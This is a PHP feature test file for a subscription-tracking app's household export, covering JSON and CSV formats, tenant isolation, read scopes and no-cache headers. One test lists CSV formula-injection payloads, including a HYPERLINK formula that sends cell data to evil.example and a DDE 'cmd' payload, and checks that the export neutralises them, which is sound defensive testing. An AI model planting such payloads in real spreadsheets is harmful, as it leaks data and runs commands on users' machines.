<?php

namespace Tests\Feature\Export;

use App\Actions\Subscriptions\RecordPriceChange;
use App\Enums\HouseholdPermission;
use App\Enums\HouseholdRole;
use App\Enums\PermissionScope;
use App\Enums\SubscriptionStatus;
use App\Export\ExportContext;
use App\Export\ExportPart;
use App\Export\ExportRegistry;
use App\Export\ExportScope;
use App\Export\HouseholdExport;
use App\Models\Category;
use App\Models\Household;
use App\Models\Payment;
use App\Models\PaymentMethod;
use App\Models\Subscription;
use App\Models\User;
use App\ValueObjects\Money;
use DateTimeImmutable;
use Illuminate\Auth\Access\AuthorizationException;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\DB;
use Spatie\Permission\Models\Permission;
use Spatie\Permission\Models\Role;
use Symfony\Component\HttpFoundation\StreamedResponse;
use Tests\Concerns\BuildsSubscriptions;
use Tests\Concerns\ReadsZip;
use Tests\TestCase;

/**
 * What an export holds and how it is written: the JSON and CSV formats, the Household's own data only, the read scope,
 * and the headers that keep the file from being cached.
 */
class ExportContentTest extends TestCase
{
    use BuildsSubscriptions, ReadsZip, RefreshDatabase;

    private Category $streaming;

    private PaymentMethod $visa;

    protected function setUp(): void
    {
        parent::setUp();

        $this->makeHousehold();
        $this->household->forceFill(['name' => 'The Smiths'])->save();
        $this->streaming = Category::factory()->create(['household_id' => $this->household->id, 'name' => 'Streaming']);
        $this->visa = PaymentMethod::factory()->create(['household_id' => $this->household->id, 'name' => 'Visa ending 42']);
    }

    private function download(string $format, ?User $as = null, string $scope = 'visible')
    {
        return $this->actingAs($as ?? $this->owner)
            ->get(route('households.export.download', [$this->household, $format]).'?scope='.$scope);
    }

    /**
     * @return array<string, mixed>
     */
    private function jsonExport(?User $as = null, string $scope = 'visible'): array
    {
        return json_decode($this->download('json', $as, $scope)->assertOk()->streamedContent(), true, flags: JSON_THROW_ON_ERROR);
    }

    /**
     * @return array<string, list<list<string|null>>>
     */
    private function csvExport(?User $as = null, string $scope = 'visible'): array
    {
        $files = $this->unzip($this->download('csv', $as, $scope)->assertOk()->streamedContent())['files'];

        return array_combine(
            array_map(fn (string $name) => basename($name, '.csv'), array_keys($files)),
            array_map(fn (string $csv) => $this->csvRows($csv), $files),
        );
    }

    private function netflix(array $attributes = []): Subscription
    {
        return $this->subscription([
            'name' => 'Netflix',
            'notes' => 'Family plan',
            'url' => 'https://netflix.example',
            'price_minor' => 1299,
            'currency' => 'EUR',
            'cycle_count' => 1,
            'category_id' => $this->streaming->id,
            'payment_method_id' => $this->visa->id,
            'next_payment_date' => '2027-01-15',
            'cycle_start_date' => '2026-12-15',
            ...$attributes,
        ]);
    }

    public function test_the_json_holds_the_household_and_every_list_with_a_version(): void
    {
        $subscription = $this->netflix();

        $export = $this->jsonExport();

        $this->assertSame('abonemen-export', $export['format']);
        $this->assertSame(1, $export['version']);
        $this->assertSame('visible', $export['scope']);
        $this->assertMatchesRegularExpression('/^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/', $export['exported_at']);
        $this->assertSame(
            ['id' => $this->household->ulid, 'name' => 'The Smiths', 'main_currency' => 'EUR', 'timezone' => 'Europe/Amsterdam'],
            $export['household'],
        );
        $this->assertSame(['subscriptions', 'price_history', 'commitments', 'payments', 'categories', 'payment_methods', 'tags', 'subscription_tags', 'members', 'budgets'], array_slice(array_keys($export), 5));

        $this->assertCount(1, $export['subscriptions']);
        $this->assertSame([
            'id' => $subscription->id,
            'name' => 'Netflix',
            'notes' => 'Family plan',
            'url' => 'https://netflix.example',
            'price' => '12.99',
            'price_minor' => 1299,
            'currency' => 'EUR',
            'cycle_count' => 1,
            'cycle_unit' => 'month',
            'cycle_start_date' => '2026-12-15',
            'next_payment_date' => '2027-01-15',
            'renews_automatically' => true,
            'status' => 'active',
            'resume_on' => null,
            'ends_on' => null,
            'holder_id' => $subscription->holder_id,
            'holder' => $this->owner->name,
            'category_id' => $this->streaming->id,
            'category' => 'Streaming',
            'payment_method_id' => $this->visa->id,
            'payment_method' => 'Visa ending 42',
            'has_logo' => false,
            'created_at' => $subscription->created_at->utc()->format('Y-m-d\TH:i:s\Z'),
            'updated_at' => $subscription->updated_at->utc()->format('Y-m-d\TH:i:s\Z'),
        ], $export['subscriptions'][0]);

        $this->assertContains('Streaming', array_column($export['categories'], 'name'));
        $this->assertSame([['id' => $this->visa->id, 'name' => 'Visa ending 42']], $export['payment_methods']);
        $this->assertSame(
            ['id' => $this->memberOf($this->owner)->id, 'name' => $this->owner->name, 'nickname' => null, 'role' => 'owner'],
            $export['members'][0],
        );
    }

    public function test_a_price_is_written_with_its_currencys_own_decimals(): void
    {
        $this->netflix(['price_minor' => 5, 'currency' => 'EUR']);
        $this->netflix(['price_minor' => 1500, 'currency' => 'JPY']);
        $this->netflix(['price_minor' => 1234, 'currency' => 'KWD']);

        $this->assertSame(['0.05', '1500', '1.234'], array_column($this->jsonExport()['subscriptions'], 'price'));
    }

    public function test_the_csv_is_a_zip_with_one_file_per_list_and_the_version_in_its_comment(): void
    {
        $this->netflix();

        $zip = $this->download('csv')->assertOk()->streamedContent();
        $read = $this->unzip($zip);

        $this->assertSame(['subscriptions.csv', 'price_history.csv', 'commitments.csv', 'payments.csv', 'categories.csv', 'payment_methods.csv', 'tags.csv', 'subscription_tags.csv', 'members.csv', 'budgets.csv'], array_keys($read['files']));
        $this->assertSame('abonemen-export version 1', $read['comment']);

        $rows = $this->csvRows($read['files']['subscriptions.csv']);

        $this->assertSame(
            ['id', 'name', 'notes', 'url', 'price', 'price_minor', 'currency', 'cycle_count', 'cycle_unit', 'cycle_start_date', 'next_payment_date', 'renews_automatically', 'status', 'resume_on', 'ends_on', 'holder_id', 'holder', 'category_id', 'category', 'payment_method_id', 'payment_method', 'has_logo', 'created_at', 'updated_at'],
            $rows[0],
        );
        $this->assertCount(2, $rows);
        $this->assertSame(['Netflix', 'Family plan', 'https://netflix.example', '12.99', '1299', 'EUR'], array_slice($rows[1], 1, 6));
        $this->assertSame('true', $rows[1][11]);
        $this->assertSame(['active', '', ''], array_slice($rows[1], 12, 3));
        $this->assertSame(['name'], array_slice($this->csvExport()['categories'][0], 1, 1));
        $this->assertSame([['id', 'name'], [(string) $this->visa->id, 'Visa ending 42']], $this->csvExport()['payment_methods']);
    }

    public function test_the_csv_is_utf8_without_a_byte_order_mark_and_ends_lines_in_crlf(): void
    {
        $this->netflix(['name' => 'Café ☕ 日本', 'notes' => "two\nlines, with \"quotes\""]);

        $files = $this->unzip($this->download('csv')->streamedContent())['files'];
        $csv = $files['subscriptions.csv'];

        $this->assertStringStartsWith('id,name,notes', $csv);
        $this->assertTrue(mb_check_encoding($csv, 'UTF-8'));
        $this->assertStringContainsString("\r\n", $csv);
        $this->assertStringContainsString('Café ☕ 日本', $csv);
        $this->assertSame("two\nlines, with \"quotes\"", $this->csvRows($csv)[1][2]);
        $this->assertSame('Café ☕ 日本', $this->jsonExport()['subscriptions'][0]['name']);
    }

    public function test_a_cell_that_would_run_as_a_formula_is_neutralised_in_the_csv_and_untouched_in_the_json(): void
    {
        $attacks = [
            '=HYPERLINK("https://evil.example/?"&A1,"Click")',
            '+cmd|\' /C calc\'!A0',
            '-2+3',
            '@SUM(1+1)',
            "\t=1+1",
            "\r=1+1",
        ];

        foreach ($attacks as $attack) {
            $this->netflix(['name' => $attack, 'notes' => $attack]);
        }

        $rows = $this->csvExport()['subscriptions'];

        foreach ($attacks as $index => $attack) {
            $this->assertSame("'".$attack, $rows[$index + 1][1], 'The name is neutralised.');
            $this->assertSame("'".$attack, $rows[$index + 1][2], 'The notes are neutralised.');
        }

        $this->assertSame($attacks, array_column($this->jsonExport()['subscriptions'], 'name'), 'JSON is data, not a spreadsheet.');
    }

    public function test_the_other_lists_are_neutralised_too(): void
    {
        Category::factory()->create(['household_id' => $this->household->id, 'name' => '=1+1']);
        PaymentMethod::factory()->create(['household_id' => $this->household->id, 'name' => '@evil']);

        $csv = $this->csvExport();

        $this->assertContains("'=1+1", array_column($csv['categories'], 1));
        $this->assertContains("'@evil", array_column($csv['payment_methods'], 1));
    }

    public function test_it_never_holds_anything_of_another_household(): void
    {
        $this->netflix();

        $other = Household::factory()->create(['name' => 'Other Family']);
        $otherOwner = $this->userWith(HouseholdRole::Owner, $other);
        Category::factory()->create(['household_id' => $other->id, 'name' => 'Secret category']);
        PaymentMethod::factory()->create(['household_id' => $other->id, 'name' => 'Secret card']);
        $this->subscription(['name' => 'Secret subscription', 'holder_id' => $this->memberOf($otherOwner, $other)->id, 'category_id' => $other->fallbackCategory()->id], $other);

        foreach (['visible', 'household'] as $scope) {
            $json = $this->download('json', $this->owner, $scope)->streamedContent();
            $csv = implode('', $this->unzip($this->download('csv', $this->owner, $scope)->streamedContent())['files']);

            foreach ([$json, $csv] as $output) {
                $this->assertStringContainsString('Netflix', $output);

                foreach (['Secret subscription', 'Secret category', 'Secret card', 'Other Family', $otherOwner->name, $other->ulid] as $secret) {
                    $this->assertStringNotContainsString($secret, $output, "{$scope} export holds {$secret}");
                }
            }
        }
    }

    public function test_it_never_holds_an_email_address_or_a_password(): void
    {
        $this->netflix();

        $json = $this->download('json')->streamedContent();

        $this->assertStringNotContainsString($this->owner->email, $json);
        $this->assertStringNotContainsString('password', $json);
    }

    public function test_a_viewer_and_an_editor_export_the_same_as_the_owners_visible_export_until_visibility_exists(): void
    {
        $this->netflix();

        $ownerSees = $this->jsonExport($this->owner)['subscriptions'];

        foreach ([HouseholdRole::Editor, HouseholdRole::Viewer] as $role) {
            $this->assertSame($ownerSees, $this->jsonExport($this->userWith($role))['subscriptions']);
        }

        $this->assertSame($ownerSees, $this->jsonExport($this->owner, 'household')['subscriptions']);
        $this->assertSame('household', $this->jsonExport($this->owner, 'household')['scope']);
    }

    public function test_the_visible_export_follows_the_read_scope_of_the_user(): void
    {
        $user = User::factory()->create();
        $this->household->members()->create(['name' => $user->name, 'user_id' => $user->id]);
        $role = Role::create(['name' => 'self-only', 'guard_name' => 'web', 'household_id' => $this->household->id]);
        $role->givePermissionTo(Permission::findOrCreate(HouseholdPermission::ReadData->named(PermissionScope::Own), 'web'));
        $user->assignHouseholdRole($this->household, 'self-only');
        $user = $user->fresh();

        $own = $this->netflix(['name' => 'Mine', 'holder_id' => $this->memberOf($user)->id]);
        $this->netflix(['name' => 'Not mine']);

        $export = $this->jsonExport($user);

        $this->assertSame(['Mine'], array_column($export['subscriptions'], 'name'));
        $this->assertSame([$own->id], array_column($export['subscriptions'], 'id'));

        // The Owner's whole-Household export is not narrowed by what a role may read.
        $this->assertSame(['Mine', 'Not mine'], array_column($this->jsonExport($this->owner, 'household')['subscriptions'], 'name'));
    }

    public function test_the_response_is_streamed_never_cached_and_named_without_anything_protected(): void
    {
        $this->travelTo('2027-03-04 10:00:00');
        $this->netflix(['name' => 'Secret Name']);

        foreach (['json' => 'json', 'csv' => 'zip'] as $format => $extension) {
            $response = $this->download($format)->assertOk();

            $this->assertInstanceOf(StreamedResponse::class, $response->baseResponse);
            $this->assertStringContainsString('no-store', $response->headers->get('Cache-Control'));
            $this->assertStringContainsString('private', $response->headers->get('Cache-Control'));
            $this->assertSame('no-cache', $response->headers->get('Pragma'));
            $this->assertSame('nosniff', $response->headers->get('X-Content-Type-Options'));

            $disposition = $response->headers->get('Content-Disposition');
            $this->assertStringStartsWith('attachment;', $disposition);
            $this->assertStringContainsString('abonemen-'.strtolower($this->household->ulid).'-2027-03-04.'.$extension, $disposition);

            foreach (['Smiths', 'Secret', 'Netflix', $this->owner->name] as $protected) {
                $this->assertStringNotContainsString($protected, $disposition);
            }
        }

        $this->assertStringContainsString('-whole-2027-03-04.json', $this->download('json', $this->owner, 'household')->headers->get('Content-Disposition'));
        $this->assertStringStartsWith('application/json', $this->download('json')->headers->get('Content-Type'));
        $this->assertSame('application/zip', $this->download('csv')->headers->get('Content-Type'));
    }

    public function test_the_filename_uses_the_households_own_date(): void
    {
        // 23:30 in UTC on the 31st is already the 1st in Amsterdam.
        $this->travelTo('2026-12-31 23:30:00');

        $this->assertStringContainsString('-2027-01-01.json', $this->download('json')->headers->get('Content-Disposition'));
    }

    public function test_a_household_with_nothing_in_it_still_exports_valid_files(): void
    {
        $json = $this->jsonExport();

        $this->assertSame([], $json['subscriptions']);
        $this->assertSame([['id', 'name', 'notes', 'url']], array_map(fn ($row) => array_slice($row, 0, 4), $this->csvExport()['subscriptions']));
    }

    public function test_more_subscriptions_than_one_chunk_all_arrive_once_in_order(): void
    {
        $holder = $this->memberOf($this->owner)->id;
        $now = now();
        $rows = [];

        // Insert through the model once, then copy the sealed row, so that the test stays fast.
        $template = $this->netflix(['name' => 'Template']);
        $template->delete();
        $attributes = collect($template->getRawOriginal())->except('id')->all();

        for ($i = 0; $i < 450; $i++) {
            $rows[] = [...$attributes, 'created_at' => $now, 'updated_at' => $now];
        }

        DB::table('subscriptions')->insert($rows);

        $ids = array_column($this->jsonExport()['subscriptions'], 'id');
        $csvIds = array_slice(array_column($this->csvExport()['subscriptions'], 0), 1);

        $this->assertCount(450, $ids);
        $this->assertSame(array_values(array_unique($ids)), $ids);
        $this->assertSame($ids, array_map('intval', $csvIds));
        $this->assertSame($ids, collect($ids)->sort()->values()->all());
        $this->assertSame($holder, $this->jsonExport()['subscriptions'][0]['holder_id']);
    }

    public function test_reading_does_not_ask_the_database_once_per_subscription(): void
    {
        $this->netflix();

        // The first request warms what every request shares (the permission cache, the Household's key).
        $this->download('json')->streamedContent();

        $count = function (): int {
            DB::flushQueryLog();
            $this->download('json')->streamedContent();

            return count(DB::getQueryLog());
        };

        DB::enableQueryLog();
        $few = $count();

        foreach (range(1, 20) as $i) {
            $this->netflix(['name' => "Service {$i}"]);
        }

        $this->assertSame($few, $count());
    }

    public function test_the_price_history_holds_every_price_of_the_exported_subscriptions(): void
    {
        $subscription = $this->netflix();
        app(RecordPriceChange::class)->handle($subscription, new DateTimeImmutable('2027-02-01'), Money::parse('14.99', 'EUR'));

        $history = $this->jsonExport()['price_history'];

        $this->assertSame([
            ['subscription_id' => $subscription->id, 'effective_from' => '2026-12-15', 'price' => '12.99', 'price_minor' => 1299, 'currency' => 'EUR'],
            ['subscription_id' => $subscription->id, 'effective_from' => '2027-02-01', 'price' => '14.99', 'price_minor' => 1499, 'currency' => 'EUR'],
        ], array_map(fn (array $row) => array_diff_key($row, ['id' => 0]), $history));

        $csv = $this->csvExport()['price_history'];
        $this->assertSame(['id', 'subscription_id', 'effective_from', 'price', 'price_minor', 'currency'], $csv[0]);
        $this->assertCount(3, $csv);
    }

    public function test_the_price_history_follows_the_same_read_scope_and_household_as_the_subscriptions(): void
    {
        $user = User::factory()->create();
        $this->household->members()->create(['name' => $user->name, 'user_id' => $user->id]);
        $role = Role::create(['name' => 'self-only', 'guard_name' => 'web', 'household_id' => $this->household->id]);
        $role->givePermissionTo(Permission::findOrCreate(HouseholdPermission::ReadData->named(PermissionScope::Own), 'web'));
        $user->assignHouseholdRole($this->household, 'self-only');
        $user = $user->fresh();

        $mine = $this->netflix(['holder_id' => $this->memberOf($user)->id]);
        $notMine = $this->netflix();

        $other = Household::factory()->create();
        $otherOwner = $this->userWith(HouseholdRole::Owner, $other);
        $elsewhere = $this->subscription(['holder_id' => $this->memberOf($otherOwner, $other)->id, 'category_id' => $other->fallbackCategory()->id], $other);

        $this->assertSame([$mine->id], array_column($this->jsonExport($user)['price_history'], 'subscription_id'));
        $this->assertSame([$mine->id, $notMine->id], array_column($this->jsonExport($this->owner, 'household')['price_history'], 'subscription_id'));
        $this->assertNotContains($elsewhere->id, array_column($this->jsonExport($this->owner, 'household')['price_history'], 'subscription_id'));
    }

    public function test_the_commitments_hold_the_term_and_the_fee_of_each_subscription_that_has_one(): void
    {
        $fixed = $this->netflix(['commitment_ends_on' => '2027-09-20', 'commitment_renewal_months' => 12, 'commitment_fee' => ['type' => 'fixed', 'minor' => 4550, 'currency' => 'EUR']]);
        $share = $this->netflix(['commitment_ends_on' => '2027-10-01', 'commitment_fee' => ['type' => 'share', 'hundredths' => 1250]]);
        $none = $this->netflix(['commitment_ends_on' => '2027-11-01']);
        $this->netflix();

        $rows = $this->jsonExport()['commitments'];

        $this->assertSame([
            ['subscription_id' => $fixed->id, 'ends_on' => '2027-09-20', 'renewal_months' => 12, 'fee_kind' => 'fixed', 'fee_amount' => '45.50', 'fee_amount_minor' => 4550, 'fee_currency' => 'EUR', 'fee_percent' => null],
            ['subscription_id' => $share->id, 'ends_on' => '2027-10-01', 'renewal_months' => null, 'fee_kind' => 'share', 'fee_amount' => null, 'fee_amount_minor' => null, 'fee_currency' => null, 'fee_percent' => '12.5'],
            ['subscription_id' => $none->id, 'ends_on' => '2027-11-01', 'renewal_months' => null, 'fee_kind' => 'none', 'fee_amount' => null, 'fee_amount_minor' => null, 'fee_currency' => null, 'fee_percent' => null],
        ], $rows);

        $csv = $this->csvExport()['commitments'];

        $this->assertSame(['subscription_id', 'ends_on', 'renewal_months', 'fee_kind', 'fee_amount', 'fee_amount_minor', 'fee_currency', 'fee_percent'], $csv[0]);
        $this->assertSame([(string) $fixed->id, '2027-09-20', '12', 'fixed', '45.50', '4550', 'EUR', ''], $csv[1]);
        $this->assertCount(4, $csv);
    }

    public function test_the_payments_hold_what_was_recorded_and_what_was_actually_paid(): void
    {
        $subscription = $this->netflix();
        $due = Payment::factory()->create(['subscription_id' => $subscription->id, 'due_on' => '2027-03-15']);
        $paid = Payment::factory()->paid(1089)->create(['subscription_id' => $subscription->id, 'due_on' => '2027-02-15', 'settled_at' => '2027-02-16 10:30:00']);
        $skipped = Payment::factory()->skipped()->create(['subscription_id' => $subscription->id, 'due_on' => '2027-01-15', 'settled_at' => '2027-01-20 08:00:00']);

        $this->assertSame([
            ['id' => $skipped->id, 'subscription_id' => $subscription->id, 'due_on' => '2027-01-15', 'status' => 'skipped', 'amount' => null, 'amount_minor' => null, 'currency' => null, 'settled_at' => '2027-01-20T08:00:00Z', 'rate' => null, 'rate_currency' => null, 'rate_date' => null],
            ['id' => $paid->id, 'subscription_id' => $subscription->id, 'due_on' => '2027-02-15', 'status' => 'paid', 'amount' => '10.89', 'amount_minor' => 1089, 'currency' => 'EUR', 'settled_at' => '2027-02-16T10:30:00Z', 'rate' => null, 'rate_currency' => null, 'rate_date' => null],
            ['id' => $due->id, 'subscription_id' => $subscription->id, 'due_on' => '2027-03-15', 'status' => 'due', 'amount' => null, 'amount_minor' => null, 'currency' => null, 'settled_at' => null, 'rate' => null, 'rate_currency' => null, 'rate_date' => null],
        ], collect($this->jsonExport()['payments'])->sortBy('due_on')->values()->all());

        $csv = $this->csvExport()['payments'];

        $this->assertSame(['id', 'subscription_id', 'due_on', 'status', 'amount', 'amount_minor', 'currency', 'settled_at', 'rate', 'rate_currency', 'rate_date'], $csv[0]);
        $this->assertCount(4, $csv);
        $this->assertContains('10.89', array_column($csv, 4));
    }

    public function test_a_paid_payment_exports_the_rate_it_was_converted_at(): void
    {
        $subscription = $this->netflix();
        $paid = Payment::factory()->paid(1089, 'USD')->create(['subscription_id' => $subscription->id, 'due_on' => '2027-02-15', 'rate' => '0.944733113840', 'rate_currency' => 'EUR', 'rate_date' => '2027-02-13']);

        $row = collect($this->jsonExport()['payments'])->firstWhere('id', $paid->id);

        $this->assertSame(['0.944733113840', 'EUR', '2027-02-13'], [$row['rate'], $row['rate_currency'], $row['rate_date']]);
    }

    public function test_a_household_that_never_recorded_has_an_empty_payments_list(): void
    {
        $this->netflix();

        $this->assertSame([], $this->jsonExport()['payments']);
    }

    public function test_the_payments_follow_the_same_read_scope_and_household_as_the_subscriptions(): void
    {
        $user = User::factory()->create();
        $this->household->members()->create(['name' => $user->name, 'user_id' => $user->id]);
        $role = Role::create(['name' => 'self-only', 'guard_name' => 'web', 'household_id' => $this->household->id]);
        $role->givePermissionTo(Permission::findOrCreate(HouseholdPermission::ReadData->named(PermissionScope::Own), 'web'));
        $user->assignHouseholdRole($this->household, 'self-only');

        $mine = $this->netflix(['holder_id' => $this->memberOf($user)->id]);
        $notMine = $this->netflix();
        $elsewhere = Subscription::factory()->create();
        foreach ([$mine, $notMine, $elsewhere] as $subscription) {
            Payment::factory()->create(['subscription_id' => $subscription->id]);
        }

        $this->assertSame([$mine->id], array_column($this->jsonExport($user->fresh())['payments'], 'subscription_id'));
        $this->assertSame([$mine->id, $notMine->id], array_column($this->jsonExport($this->owner, 'household')['payments'], 'subscription_id'));
    }

    public function test_the_commitments_follow_the_same_read_scope_and_household_as_the_subscriptions(): void
    {
        $user = User::factory()->create();
        $this->household->members()->create(['name' => $user->name, 'user_id' => $user->id]);
        $role = Role::create(['name' => 'self-only', 'guard_name' => 'web', 'household_id' => $this->household->id]);
        $role->givePermissionTo(Permission::findOrCreate(HouseholdPermission::ReadData->named(PermissionScope::Own), 'web'));
        $user->assignHouseholdRole($this->household, 'self-only');
        $user = $user->fresh();

        $mine = $this->netflix(['holder_id' => $this->memberOf($user)->id, 'commitment_ends_on' => '2027-09-20']);
        $notMine = $this->netflix(['commitment_ends_on' => '2027-09-20']);

        $other = Household::factory()->create();
        $otherOwner = $this->userWith(HouseholdRole::Owner, $other);
        $elsewhere = $this->subscription(['holder_id' => $this->memberOf($otherOwner, $other)->id, 'category_id' => $other->fallbackCategory()->id, 'commitment_ends_on' => '2027-09-20'], $other);

        $this->assertSame([$mine->id], array_column($this->jsonExport($user)['commitments'], 'subscription_id'));
        $this->assertSame([$mine->id, $notMine->id], array_column($this->jsonExport($this->owner, 'household')['commitments'], 'subscription_id'));
        $this->assertNotContains($elsewhere->id, array_column($this->jsonExport($this->owner, 'household')['commitments'], 'subscription_id'));
    }

    public function test_the_lifecycle_dates_are_exported(): void
    {
        $this->netflix(['status' => SubscriptionStatus::Paused, 'resume_on' => '2027-03-01']);
        $this->netflix(['status' => SubscriptionStatus::Cancelled, 'ends_on' => '2027-04-01']);

        $rows = $this->jsonExport()['subscriptions'];

        $this->assertSame(['paused', '2027-03-01', null], [$rows[0]['status'], $rows[0]['resume_on'], $rows[0]['ends_on']]);
        $this->assertSame(['cancelled', null, '2027-04-01'], [$rows[1]['status'], $rows[1]['resume_on'], $rows[1]['ends_on']]);
    }

    public function test_a_new_list_is_added_to_both_formats_by_registering_one_part(): void
    {
        $this->netflix();

        app(ExportRegistry::class)->add(new class implements ExportPart
        {
            public function name(): string
            {
                return 'insurances';
            }

            public function columns(): array
            {
                return ['subscription_id', 'fee'];
            }

            public function rows(ExportContext $context): iterable
            {
                // A part that hangs off Subscriptions starts from the context, so it can only reach what the requester may read.
                foreach ($context->subscriptions()->get() as $subscription) {
                    yield ['subscription_id' => $subscription->id, 'fee' => $subscription->price_minor];
                }
            }
        });

        $json = $this->jsonExport();
        $this->assertSame([['subscription_id' => 1, 'fee' => 1299]], $json['insurances']);
        $this->assertSame('insurances', array_key_last($json));
        $this->assertArrayHasKey('insurances', $this->csvExport());
    }

    public function test_a_context_cannot_be_made_for_someone_who_may_not_export(): void
    {
        $viewer = $this->userWith(HouseholdRole::Viewer);
        $stranger = User::factory()->create();

        $this->assertSame(ExportScope::Visible, ExportContext::for($this->household, $viewer, ExportScope::Visible)->scope);

        foreach ([[$viewer, ExportScope::Household], [$stranger, ExportScope::Visible]] as [$user, $scope]) {
            try {
                ExportContext::for($this->household, $user, $scope);
                $this->fail('The context was made.');
            } catch (AuthorizationException) {
                $this->assertTrue(true);
            }
        }

        $this->assertInstanceOf(HouseholdExport::class, app(HouseholdExport::class));
    }
}
